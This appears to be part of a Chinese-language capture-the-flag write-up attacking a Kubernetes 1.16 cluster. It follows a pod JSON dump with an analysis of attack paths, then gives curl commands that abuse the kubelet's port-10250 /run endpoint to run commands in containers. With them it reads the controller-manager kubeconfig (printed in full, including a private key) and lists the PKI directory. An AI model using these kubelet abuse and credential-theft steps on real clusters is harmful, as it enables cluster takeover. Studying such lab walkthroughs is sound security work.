        "restartPolicy": "Always",
        "terminationGracePeriodSeconds": 30,
        "dnsPolicy": "ClusterFirst",
        "serviceAccountName": "flannel",
        "serviceAccount": "flannel",
        "nodeName": "web",
        "hostNetwork": true,
        "securityContext": {

        },
        "affinity": {
          "nodeAffinity": {
            "requiredDuringSchedulingIgnoredDuringExecution": {
              "nodeSelectorTerms": [
                {
                  "matchFields": [
                    {
                      "key": "metadata.name",
                      "operator": "In",
                      "values": [
                        "web"
                      ]
                    }
                  ]
                }
              ]
            }
          }
        },
        "schedulerName": "default-scheduler",
        "tolerations": [
          {
            "operator": "Exists",
            "effect": "NoSchedule"
          },
          {
            "key": "node.kubernetes.io/not-ready",
            "operator": "Exists",
            "effect": "NoExecute"
          },
          {
            "key": "node.kubernetes.io/unreachable",
            "operator": "Exists",
            "effect": "NoExecute"
          },
          {
            "key": "node.kubernetes.io/disk-pressure",
            "operator": "Exists",
            "effect": "NoSchedule"
          },
          {
            "key": "node.kubernetes.io/memory-pressure",
            "operator": "Exists",
            "effect": "NoSchedule"
          },
          {
            "key": "node.kubernetes.io/pid-pressure",
            "operator": "Exists",
            "effect": "NoSchedule"
          },
          {
            "key": "node.kubernetes.io/unschedulable",
            "operator": "Exists",
            "effect": "NoSchedule"
          },
          {
            "key": "node.kubernetes.io/network-unavailable",
            "operator": "Exists",
            "effect": "NoSchedule"
          }
        ],
        "priority": 0,
        "enableServiceLinks": true
      },
      "status": {
        "phase": "Running",
        "conditions": [
          {
            "type": "Initialized",
            "status": "True",
            "lastProbeTime": null,
            "lastTransitionTime": "2026-04-16T07:57:47Z"
          },
          {
            "type": "Ready",
            "status": "True",
            "lastProbeTime": null,
            "lastTransitionTime": "2026-07-14T12:54:08Z"
          },
          {
            "type": "ContainersReady",
            "status": "True",
            "lastProbeTime": null,
            "lastTransitionTime": "2026-07-14T12:54:08Z"
          },
          {
            "type": "PodScheduled",
            "status": "True",
            "lastProbeTime": null,
            "lastTransitionTime": "2026-04-16T07:57:47Z"
          }
        ],
        "hostIP": "192.168.1.56",
        "podIP": "192.168.1.56",
        "podIPs": [
          {
            "ip": "192.168.1.56"
          }
        ],
        "startTime": "2026-04-16T07:57:47Z",
        "containerStatuses": [
          {
            "name": "kube-flannel",
            "state": {
              "running": {
                "startedAt": "2026-07-14T12:54:08Z"
              }
            },
            "lastState": {
              "terminated": {
                "exitCode": 1,
                "reason": "Error",
                "startedAt": "2026-07-14T12:53:26Z",
                "finishedAt": "2026-07-14T12:53:57Z",
                "containerID": "docker://d464a122c5f49b42c3cbd63e123304c279a7aec81b4e4d09d808e4fc43b8f579"
              }
            },
            "ready": true,
            "restartCount": 10,
            "image": "quay.io/coreos/flannel:v0.11.0-amd64",
            "imageID": "docker-pullable://quay.io/coreos/flannel@sha256:7806805c93b20a168d0bbbd25c6a213f00ac58a511c47e8fa6409543528a204e",
            "containerID": "docker://f77aaa45c41b3b21922186653e3321f4c3d2c1cf0e6a034faa6cc6acf89ef073",
            "started": true
          }
        ],
        "qosClass": "BestEffort"
      }
    },
    {
      "metadata": {
        "name": "kube-proxy-j874v",
        "generateName": "kube-proxy-",
        "namespace": "kube-system",
        "selfLink": "/api/v1/namespaces/kube-system/pods/kube-proxy-j874v",
        "uid": "84ee99bb-d025-4b62-a2dd-44012d40d1e3",
        "resourceVersion": "7009",
        "creationTimestamp": "2026-04-16T08:19:40Z",
        "labels": {
          "controller-revision-hash": "844c78dc9",
          "k8s-app": "kube-proxy",
          "pod-template-generation": "1"
        },
        "annotations": {
          "kubernetes.io/config.seen": "2026-07-14T12:53:24.697704232Z",
          "kubernetes.io/config.source": "api"
        },
        "ownerReferences": [
          {
            "apiVersion": "apps/v1",
            "kind": "DaemonSet",
            "name": "kube-proxy",
            "uid": "ce02234e-3c04-4cd6-bd21-c2c04ec22234",
            "controller": true,
            "blockOwnerDeletion": true
          }
        ]
      },
      "spec": {
        "volumes": [
          {
            "name": "kube-proxy",
            "configMap": {
              "name": "kube-proxy",
              "defaultMode": 420
            }
          },
          {
            "name": "xtables-lock",
            "hostPath": {
              "path": "/run/xtables.lock",
              "type": "FileOrCreate"
            }
          },
          {
            "name": "lib-modules",
            "hostPath": {
              "path": "/lib/modules",
              "type": ""
            }
          },
          {
            "name": "kube-proxy-token-kbw4r",
            "secret": {
              "secretName": "kube-proxy-token-kbw4r",
              "defaultMode": 420
            }
          }
        ],
        "containers": [
          {
            "name": "kube-proxy",
            "image": "registry.aliyuncs.com/google_containers/kube-proxy:v1.16.5",
            "command": [
              "/usr/local/bin/kube-proxy",
              "--config=/var/lib/kube-proxy/config.conf",
              "--hostname-override=$(NODE_NAME)"
            ],
            "env": [
              {
                "name": "NODE_NAME",
                "valueFrom": {
                  "fieldRef": {
                    "apiVersion": "v1",
                    "fieldPath": "spec.nodeName"
                  }
                }
              }
            ],
            "resources": {

            },
            "volumeMounts": [
              {
                "name": "kube-proxy",
                "mountPath": "/var/lib/kube-proxy"
              },
              {
                "name": "xtables-lock",
                "mountPath": "/run/xtables.lock"
              },
              {
                "name": "lib-modules",
                "readOnly": true,
                "mountPath": "/lib/modules"
              },
              {
                "name": "kube-proxy-token-kbw4r",
                "readOnly": true,
                "mountPath": "/var/run/secrets/kubernetes.io/serviceaccount"
              }
            ],
            "terminationMessagePath": "/dev/termination-log",
            "terminationMessagePolicy": "File",
            "imagePullPolicy": "IfNotPresent",
            "securityContext": {
              "privileged": true
            }
          }
        ],
        "restartPolicy": "Always",
        "terminationGracePeriodSeconds": 30,
        "dnsPolicy": "ClusterFirst",
        "nodeSelector": {
          "beta.kubernetes.io/os": "linux"
        },
        "serviceAccountName": "kube-proxy",
        "serviceAccount": "kube-proxy",
        "nodeName": "web",
        "hostNetwork": true,
        "securityContext": {

        },
        "affinity": {
          "nodeAffinity": {
            "requiredDuringSchedulingIgnoredDuringExecution": {
              "nodeSelectorTerms": [
                {
                  "matchFields": [
                    {
                      "key": "metadata.name",
                      "operator": "In",
                      "values": [
                        "web"
                      ]
                    }
                  ]
                }
              ]
            }
          }
        },
        "schedulerName": "default-scheduler",
        "tolerations": [
          {
            "key": "CriticalAddonsOnly",
            "operator": "Exists"
          },
          {
            "operator": "Exists"
          },
          {
            "key": "node.kubernetes.io/not-ready",
            "operator": "Exists",
            "effect": "NoExecute"
          },
          {
            "key": "node.kubernetes.io/unreachable",
            "operator": "Exists",
            "effect": "NoExecute"
          },
          {
            "key": "node.kubernetes.io/disk-pressure",
            "operator": "Exists",
            "effect": "NoSchedule"
          },
          {
            "key": "node.kubernetes.io/memory-pressure",
            "operator": "Exists",
            "effect": "NoSchedule"
          },
          {
            "key": "node.kubernetes.io/pid-pressure",
            "operator": "Exists",
            "effect": "NoSchedule"
          },
          {
            "key": "node.kubernetes.io/unschedulable",
            "operator": "Exists",
            "effect": "NoSchedule"
          },
          {
            "key": "node.kubernetes.io/network-unavailable",
            "operator": "Exists",
            "effect": "NoSchedule"
          }
        ],
        "priorityClassName": "system-node-critical",
        "priority": 2000001000,
        "enableServiceLinks": true
      },
      "status": {
        "phase": "Running",
        "conditions": [
          {
            "type": "Initialized",
            "status": "True",
            "lastProbeTime": null,
            "lastTransitionTime": "2026-04-16T08:19:40Z"
          },
          {
            "type": "Ready",
            "status": "True",
            "lastProbeTime": null,
            "lastTransitionTime": "2026-07-14T12:53:27Z"
          },
          {
            "type": "ContainersReady",
            "status": "True",
            "lastProbeTime": null,
            "lastTransitionTime": "2026-07-14T12:53:27Z"
          },
          {
            "type": "PodScheduled",
            "status": "True",
            "lastProbeTime": null,
            "lastTransitionTime": "2026-04-16T08:19:40Z"
          }
        ],
        "hostIP": "192.168.1.56",
        "podIP": "192.168.1.56",
        "podIPs": [
          {
            "ip": "192.168.1.56"
          }
        ],
        "startTime": "2026-04-16T08:19:40Z",
        "containerStatuses": [
          {
            "name": "kube-proxy",
            "state": {
              "running": {
                "startedAt": "2026-07-14T12:53:27Z"
              }
            },
            "lastState": {
              "terminated": {
                "exitCode": 255,
                "reason": "Error",
                "startedAt": "2026-04-17T17:26:51Z",
                "finishedAt": "2026-07-14T20:52:51Z",
                "containerID": "docker://c326f93b41399ca58a0f908c4f73c348dcb15c8510d7f859318ad6c680d80ad0"
              }
            },
            "ready": true,
            "restartCount": 5,
            "image": "registry.aliyuncs.com/google_containers/kube-proxy:v1.16.5",
            "imageID": "docker-pullable://registry.aliyuncs.com/google_containers/kube-proxy@sha256:166939d1b8d0988d675a027f459e40fbded092887905cc1b62b7e4cb67d493c5",
            "containerID": "docker://48df4ef8b8715689797003d2b1a893bae310c346917859f23f95861a736b81a6",
            "started": true
          }
        ],
        "qosClass": "BestEffort"
      }
    }
  ]
}
```

### k8s 分析

- **集群版本**: Kubernetes v 1.16.5 (`kube-apiserver` 镜像)
- **节点名称**: `web` (从 `nodeName: "web"` 确认)
- **节点 IP**: `192.168.1.56` (从 `hostIP` 确认)
- **关键组件**: etcd, kube-apiserver, kube-controller-manager, kube-scheduler, flannel, kube-proxy
- **网络模式**: 所有 Pod 均配置 `hostNetwork: true`，意味着它们直接共享宿主机的网络栈。

A. 控制器管理器 Kubeconfig

- **Pod**: `kube-controller-manager-web`
- **挂载文件**: `/etc/kubernetes/controller-manager.conf` (路径: `spec.volumes.kubeconfig.hostPath.path`)
- **分析**: 这是一个标准的 Kubeconfig 文件，通常包含：
  - `certificate-authority-data` (CA 证书)
  - `client-certificate-data` (客户端证书)
  - `client-key-data` (**客户端私钥**)
- **权限**: `system:controller-manager` 用户通常拥有集群的**写权限**，可以创建 Pod、读取 Secrets。
- **利用**: 获取此文件后，可直接构造 `kubectl` 命令或 API 请求操作集群。

B. 特权容器 (Privileged Containers)

- **Pod**: `kube-flannel-ds-7tjnc` (Flannel) 和 `kube-proxy-j874v`
- **配置**: `spec.containers.securityContext.privileged: true`
- **分析**: 特权容器拥有宿主机的所有设备访问权限。虽然 `hostPID` 未显式设置为 `true`，但特权容器通常可以通过访问 Docker Socket (如果挂载) 或 `/proc/1/root` (如果 PID 命名空间共享) 来逃逸。
- **利用**: 进入这些容器可直接在宿主机上执行命令，读取 `/flag`。

C. PKI 证书目录

- **Pod**: `kube-apiserver-web` 和 `kube-controller-manager-web`
- **挂载目录**: `/etc/kubernetes/pki` (只读)
- **分析**: 该目录包含 `ca.crt`, `apiserver.crt`, `apiserver.key` 等。
  - **关键点**: `kube-controller-manager-web` 挂载了整个 `/etc/kubernetes/pki`。如果宿主机上 `ca.key` (CA 私钥) 位于此目录且权限允许容器 root 读取，攻击者可以**伪造任何用户的证书** (包括 `admin`)。
  - 即使没有 `ca.key`，拥有 `controller-manager.conf` 中的私钥也足以进行认证。

那么我们的目标是

### 任意容器内执行命令

```bash
curl -k https://172.17.0.1:10250/run/kube-system/kube-controller-manager-web/kube-controller-manager -d "cmd=cat /etc/kubernetes/controller-manager.conf"

curl -k https://172.17.0.1:10250/run/kube-system/kube-apiserver-web/kube-apiserver -d "cmd=ls -la /etc/kubernetes/pki"
```

拿到 kubeconfig

```yaml
apiVersion: v1
clusters:
- cluster:
    certificate-authority-data: LS0tLS1CRUdJTiBDRVJUSUZJQ0FURS0tLS0tCk1JSUN5RENDQWJDZ0F3SUJBZ0lCQURBTkJna3Foa2lHOXcwQkFRc0ZBREFWTVJNd0VRWURWUVFERXdwcmRXSmwKY201bGRHVnpNQjRYRFRJMk1EUXhOakEzTlRVME0xb1hEVE0yTURReE16QTNOVFUwTTFvd0ZURVRNQkVHQTFVRQpBeE1LYTNWaVpYSnVaWFJsY3pDQ0FTSXdEUVlKS29aSWh2Y05BUUVCQlFBRGdnRVBBRENDQVFvQ2dnRUJBTE1qCmVOcG16aGZ0OG5oUDBNOVpSSUpyQlVXZSttVWlaZFpINzFGSysvdmNub1pub3lNWlJBTmthczgvM1huT2ZuT3YKUzlQMWJ5M2RKdFJmR1hFQ25jUXJCb3prempyaUhOa0xZb21xQUJxREJqRGpsQkZyRVdjUkFFbmZpUlJSWUhDTgpKQ3FsNlFjb3pzek5SYU5IS0JzejFhQnFYVmZYSFFWR0s4cVcyZU51cmF2UHl1eUIrclQ3U2JvL2pvKzhQVVdmCkpMWWNJcnd6U2Z5L1dkMFZlc0IwV1N5YWs3TGZRMWhweS81bTArUStsWk5ON0xsWXl6TStxSFd6VVcvajVPVHgKcDVBZXJ1RnBBbWR5M2xsNnFITERvOG5zOTZJK0pVQ2kxZGdRUE4xYUpkK1F3OGEwcUFZMGhSdVcrTjEyblUwQgowNEMvTVJvQVY5WS93TmkxSXNVQ0F3RUFBYU1qTUNFd0RnWURWUjBQQVFIL0JBUURBZ0trTUE4R0ExVWRFd0VCCi93UUZNQU1CQWY4d0RRWUpLb1pJaHZjTkFRRUxCUUFEZ2dFQkFJam1jMFdIbGY4VXp3K0tzNUdJWmhBYlZVTGMKYUxhY1lRbVNxZ3VmNlRGNlhsZkw1M0Y5MDZhQ0xBK3pKSzZHRmdzbWNYZHlEL2pPOGk4cXQweXA4Qko4aUFiRgpidTI1ZWdHMm1iT0xMY2FyMEVOcXdOMGpDSlJ5VGQxWHdFMEUzYUExYWpHWC9VUEtaS3N1bURrcUhYYXhLdk9PCk9CYzFTQThEZTNwS2xqVWxPT3FaQzcrT2laOUNOTnFvOUtPVzhRSTAxa0JaLzljbENQUWgydGpTUzlMRnV0bGQKS3lILzVWZHcxNTc5VUdtaWVRYjZmc2c3TEJ3V3MyTGIzb0x3UVprN3N1SDFNZGl0UDRnQnRuVERDZjdVaVozYwp6b1BkS2Y5cm0wajJwaU52UzBJUmw3WVZVQjRaTTBGMUhRQ0tnUUJ4U0FHZGZ2Z2luMStENDlpTHhocz0KLS0tLS1FTkQgQ0VSVElGSUNBVEUtLS0tLQo=
    server: https://192.168.1.56:6443
  name: kubernetes
contexts:
- context:
    cluster: kubernetes
    user: system:kube-controller-manager
  name: system:kube-controller-manager@kubernetes
current-context: system:kube-controller-manager@kubernetes
kind: Config
preferences: {}
users:
- name: system:kube-controller-manager
  user:
    client-certificate-data: LS0tLS1CRUdJTiBDRVJUSUZJQ0FURS0tLS0tCk1JSUM1ekNDQWMrZ0F3SUJBZ0lJSnBVV2VQSnhNRHd3RFFZSktvWklodmNOQVFFTEJRQXdGVEVUTUJFR0ExVUUKQXhNS2EzVmlaWEp1WlhSbGN6QWVGdzB5TmpBME1UWXdOelUxTkROYUZ3MHlOekEwTVRZd056VTFOVE5hTUNreApKekFsQmdOVkJBTVRIbk41YzNSbGJUcHJkV0psTFdOdmJuUnliMnhzWlhJdGJXRnVZV2RsY2pDQ0FTSXdEUVlKCktvWklodmNOQVFFQkJRQURnZ0VQQURDQ0FRb0NnZ0VCQUwzNVg4TjhQaXVGSE9NTzZOS2tFdUVJcEgySWUzSVoKWHRNdUgwMFlMUnh5Qjg3d1pHdHkyNEZxTEQvTHNwVjd3MEM1bXRYbUNYSVJoSXRZMXhtUFI0SUZzYW5CV2ExYgpIRGp1aUdRNXl1dWxZa0pFWWM0cVR5aFp6cjBzQ2NDR3gwUE1SRkc3clJzMm9lN0JFRERDMnV0aStRYjdvemxlCjQvVGgxamNrS3Y1OXByR3F5Vm9IcUdoR3JzMFFUN0dSMVFpNHNxZ2NUNWJOQmNqWHh4czlnaWZucUxXakRrZ1EKNmlMaU5YSDkyM0E0Sm5mclgyR2c0cTQ4b09WL3FkL1lXZitBcVhUYkdrN1lCTGR5WWkzRTkzTnNjU2lHVy9IZApva1Z4bU5PLytwRllnejRheTFoR20yM09GVzRTVGNFR2dNNzlzemN4YjZCTFhTSS9TK3E4U1JzQ0F3RUFBYU1uCk1DVXdEZ1lEVlIwUEFRSC9CQVFEQWdXZ01CTUdBMVVkSlFRTU1Bb0dDQ3NHQVFVRkJ3TUNNQTBHQ1NxR1NJYjMKRFFFQkN3VUFBNElCQVFBazlNVjlBc1ozQ0dsSnNUbVdBcktGVVlXejNVUHEvWWQ5c2dZYkEwNGkxS3YzaFk2MwpUZVdKUUNTVU5RcUVHUlRxWUUwckRhRTNuM1g1WER1WkdFS3R5ZHhPK1RuU3JJSmtqdEQvQmJwNkttb2pWeUE4CjF0SjRJUThJekRIdExXK2FOMlBzMFFmVS9GZGp2YVErU29lNjVTTThaUDdSYitta1Jjb1RFampHUTZGU2svR24KMVVQL3JhUmlMazVpekIweFljZFJ1cjdXenpiMWhyZjBudFBBMkJnTEFjYlc3Qy9vMnE2cWZ4NWxOWEtFOTA3WApNWVNudmVneFNsWGttMVAyZU9OOWZkbXRheDlMNTVjSVptY2dTRkJ2aGgwN3JVa3dKNFRyaDMxVnp2N1NxUWlWCjg0bWtiOFU5ak1ESTZKckFHVjNBbmlPSWNVeGZrTHBGYU91UQotLS0tLUVORCBDRVJUSUZJQ0FURS0tLS0tCg==
    client-key-data: LS0tLS1CRUdJTiBSU0EgUFJJVkFURSBLRVktLS0tLQpNSUlFcEFJQkFBS0NBUUVBdmZsZnczdytLNFVjNHc3bzBxUVM0UWlrZlloN2NobGUweTRmVFJndEhISUh6dkJrCmEzTGJnV29zUDh1eWxYdkRRTG1hMWVZSmNoR0VpMWpYR1k5SGdnV3hxY0ZaclZzY09PNklaRG5LNjZWaVFrUmgKemlwUEtGbk92U3dKd0liSFE4eEVVYnV0R3phaDdzRVFNTUxhNjJMNUJ2dWpPVjdqOU9IV055UXEvbjJtc2FySgpXZ2VvYUVhdXpSQlBzWkhWQ0xpeXFCeFBsczBGeU5mSEd6MkNKK2VvdGFNT1NCRHFJdUkxY2YzYmNEZ21kK3RmCllhRGlyanlnNVgrcDM5aFovNENwZE5zYVR0Z0V0M0ppTGNUM2MyeHhLSVpiOGQyaVJYR1kwNy82a1ZpRFBockwKV0VhYmJjNFZiaEpOd1FhQXp2MnpOekZ2b0V0ZElqOUw2cnhKR3dJREFRQUJBb0lCQUNXOFZWTmxhSXdJZ3ZadgpUYndacjA1WUF5U1VhY0QrWFNHaHRjSUFuV1ZiR1VYMzVscVpsQlNlM0c5SHJRK1laKzZCYjhveFNZc0pBOFVTClBwZnJLQThoeG1xcjUzNVI3TWM2U29sdUdXcTVqVTBRZkVVUmptdTdleCtFa2VOV1lscUxScjdkZ3NNM0ZPOXkKRmg4NWRYYndUL3NkSFEwV1ZqMmNab3JKZW1qV2dJNjNrUHg4NzJzcTZQZGdCSVhLaEhZZ2E2QXdTbnJXQjZLVwp6TVd2bzhZOStNK2kyUTE0Nm16c043NkNiTmhSbTgyMHphcDgvNkh3MTNvY3A4Mlhvd1JqYjhrRUxxNWZvQ2tlCk9acmQ5c052RW4yVWpZemNZSlpnTmFtenlZb0ZBRE9yRnRmc05HQ2RNVFdTRnorYVBMaFhWWWpLLy9WbWxCbTkKNFJtRm5CRUNnWUVBOXF1RWVtSGNsWWJGLzM3VC9wdzQ1cUp5ZnpJYitsZGsxME02RkRCUXhxZ01GOXN4V2ZEVQpOZVdtSmdRVXNEeStaVHRhTituQVBKYnJFUXdhTWtHUXVCMUg3RzM2YnBxSlFUODhqYmpjYWt2V3ViZUFQeWJLCmpNUHVtdmtUMHRLNDc5WjlTK3NFMU9tOHQzM3U0aHFXUFdCdFNWOWIwUCtjNGtmcG1WVnZZWGNDZ1lFQXhTamcKTUVweTBGVU1WL0tkeDJScmZYaFBObVlUQUc0QTBCUDdqWitGVGdHeEIzc1RRbHNOZ29kd0hzc0trcC93YzJwcAovbUhXN283ZmVnQ1JDL2Q5MjA0aWVWNjk2S2UzU3VoemNqQS9GY0tXbFZSVTZHckJwR0NudzduWHRXcG9KNzYwCnhXb2hGaENRU2ZGOVJoaUxvWCtOdmM5OFozQ0g2Q1VrSUFMd1huMENnWUFSTkZkU0hkOC93cDJ1dTA3WDlGZDMKcHA3cnhqZnpWd01lakg3Umg2a3FvZS90L2dqTUtDTDArMmFDUWtpYkhqRjlhQTFiMXY3a2V2WThReWJVbUlRYQpnMWhQNGovVVZRejdzd2hyTGhpWmhWNmRwM0hYZGNJczNVR1lKNFU5Y0JzY0IwN0g2OFZ6Z0RYOGFsa3VCZ0t5Cmx6WW9KdkdGZXo2YS9iOEtSYzQxOHdLQmdRQ3ltcUhrL1R4ZlAveExtNnlVMllLS2lqZHY5eTRWZ0pGWjdoQSsKcnBqTEhyc3BKTFJBczAxY3hxYXFMcE1vV3AwdllPSWVJTEhkTUM2QVRnMFh3eDhQVVF2bjJReSt1MWhQRXA2cQpmY3hZUVF1NndVZWR1RUF0VWFZSXA4MGlPZithcWFjSEEycHZtNWVxZElwZ3VwR2JQbnEvelR0TVZXTzR5QlNlCnJ5cmkzUUtCZ1FDeENScXR5bU1BWURSRi9SSGt2SHdXZjh4YnJqN2lORlhZeVp6bTNaUEZQcTNFSDFtOGs5UTcKNW1TNzhaNFNuRFN1QlpGTUM1enJRQ0h1RTdBYVl0M01LblFhQTg4QUlFMjlyUlE0Y3doWXZWQTlzaWc0clJqTwpOMFhxbHhTbDhKdmRXWTBDTFBsamprdnAwT2dRdzNHNHVBalpvQVhzeEJkdlRRZnNJaGVRN0E9PQotLS0tLUVORCBSU0EgUFJJVkFURSBLRVktLS0tLQo=
```

如果开启了 6443 端口就可以控制集群，创建特权 Pod，但是这里没有

所以需要 PKI，读取 PKI 下所有的证书

```bash
-rw-r--r-- 1 root root 1090 Apr 16 07:55 apiserver-etcd-client.crt
-rw------- 1 root root 1679 Apr 16 07:55 apiserver-etcd-client.key
-rw-r--r-- 1 root root 1099 Apr 16 07:55 apiserver-kubelet-client.crt
-rw------- 1 root root 1675 Apr 16 07:55 apiserver-kubelet-client.key
-rw-r--r-- 1 root root 1212 Apr 16 07:55 apiserver.crt
-rw------- 1 root root 1675 Apr 16 07:55 apiserver.key
-rw-r--r-- 1 root root 1025 Apr 16 07:55 ca.crt
-rw------- 1 root root 1675 Apr 16 07:55 ca.key
drwxr-xr-x 2 root root 4096 Apr 16 07:55 etcd
-rw-r--r-- 1 root root 1038 Apr 16 07:55 front-proxy-ca.crt
-rw------- 1 root root 1679 Apr 16 07:55 front-proxy-ca.key
-rw-r--r-- 1 root root 1058 Apr 16 07:55 front-proxy-client.crt
-rw------- 1 root root 1679 Apr 16 07:55 front-proxy-client.key
-rw------- 1 root root 1675 Apr 16 07:55 sa.key
-rw------- 1 root root  451 Apr 16 07:55 sa.pub
```
